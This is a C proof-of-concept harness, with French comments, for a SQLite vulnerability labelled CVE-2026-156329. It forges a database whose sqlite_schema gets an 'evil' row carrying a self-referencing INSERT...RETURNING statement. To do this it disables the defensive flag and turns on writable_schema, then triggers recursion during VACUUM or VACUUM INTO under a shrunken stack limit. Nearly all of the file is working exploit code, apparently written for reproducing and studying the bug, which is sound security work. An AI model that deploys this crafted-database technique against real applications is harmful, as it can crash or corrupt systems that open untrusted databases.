/* vac_test.c — CVE-2026-156329 (VACUUM / execSql recursion via sqlite_schema).
** Modes:
**   craft <db>                     : forge la base (writable_schema ON puis OFF) -> refermeture
**   vac <db> [def]                 : ouvre <db> (rw ou ro? rw) et VACUUM  (base deja forgee)
**   vacinto <db> <out> [def]       : ouvre <db> READONLY (def optionnel) et VACUUM main INTO <out>
**   poc <db> [out]                 : PoC du forum, UNE connexion : forge + writable_schema reste ON
**                                    + VACUUM (ou VACUUM main INTO <out> si out fourni)
*/
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/resource.h>
#include "sqlite3.h"

static void die(const char *m, sqlite3 *db){ fprintf(stderr, "ERR %s: %s\n", m, db?sqlite3_errmsg(db):"?"); exit(2); }

static const char *CRAFT_SQL =
  "CREATE TABLE t(x);"
  "CREATE TABLE r(s);"
  "INSERT INTO r VALUES('INSERT INTO t SELECT s FROM r RETURNING x');"
  "PRAGMA writable_schema=ON;"
  "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql)"
  " VALUES('table','evil','evil',1,(SELECT s FROM r));";

static int count_t(sqlite3 *db){
  sqlite3_stmt *st; int n=-1;
  if(sqlite3_prepare_v2(db,"SELECT count(*) FROM t",-1,&st,0)==SQLITE_OK){
    if(sqlite3_step(st)==SQLITE_ROW) n=sqlite3_column_int(st,0);
    sqlite3_finalize(st);
  }
  return n;
}

int main(int argc, char **argv){
  if(argc<3){ fprintf(stderr,"usage\n"); return 1; }
  const char *mode=argv[1], *path=argv[2];
  if(!strcmp(mode,"craft")){
    sqlite3 *db; char *e=0;
    if(sqlite3_open(path,&db)) die("open",db);
    sqlite3_db_config(db, SQLITE_DBCONFIG_DEFENSIVE, 0, (int*)0);
    char *sql = sqlite3_mprintf("%sPRAGMA writable_schema=OFF;", CRAFT_SQL);
    if(sqlite3_exec(db,sql,0,0,&e)!=SQLITE_OK){ fprintf(stderr,"craft: %s\n", e?e:"?"); return 2; }
    sqlite3_free(sql); sqlite3_close(db);
    printf("crafted %s\n", path); return 0;
  }
  { struct rlimit rl; rl.rlim_cur=rl.rlim_max=1024*1024; setrlimit(RLIMIT_STACK,&rl); }
  sqlite3 *db; char *e=0;
  if(!strcmp(mode,"poc") || !strcmp(mode,"pocinto")){
    if(sqlite3_open(path,&db)) die("open",db);
    sqlite3_db_config(db, SQLITE_DBCONFIG_DEFENSIVE, 0, (int*)0);
    int rc=sqlite3_exec(db,CRAFT_SQL,0,0,&e);
    if(rc){ printf("craft-in-conn rc=%d err=%s\n",rc,e?e:"-"); return 2; }
    if(e){sqlite3_free(e);e=0;}
    char *sql = (argc>3 && argv[3][0]) ? sqlite3_mprintf("VACUUM main INTO '%q';", argv[3]) : sqlite3_mprintf("VACUUM;");
    rc=sqlite3_exec(db,sql,0,0,&e);
    printf("VACUUM[%s] rc=%d err=%s count(t)=%d\n", mode, rc, e?e:"-", rc? -1 : count_t(db));
    fflush(stdout);
    return rc ? 1 : 0;
  }
  int def = (argc>3 && argv[3][0]=='1');
  int fl = !strcmp(mode,"vac") ? SQLITE_OPEN_READWRITE : SQLITE_OPEN_READONLY;
  if(sqlite3_open_v2(path,&db,fl,0)) die("open",db);
  if(def) sqlite3_db_config(db, SQLITE_DBCONFIG_DEFENSIVE, 1, (int*)0);
  char *sql=NULL;
  if(!strcmp(mode,"vac")) sql=sqlite3_mprintf("VACUUM;");
  else if(!strcmp(mode,"vacinto")){ if(argc<4){fprintf(stderr,"need out\n");return 1;} sql=sqlite3_mprintf("VACUUM main INTO '%q';", argv[3]); }
  int rc=sqlite3_exec(db,sql,0,0,&e);
  printf("VACUUM[%s def=%d] rc=%d err=%s\n", mode, def, rc, e?e:"-");
  if(!rc){ int n=count_t(db); printf("count(t)=%d\n", n); }
  sqlite3_free(e); sqlite3_close(db);
  return rc ? 1 : 0;
}
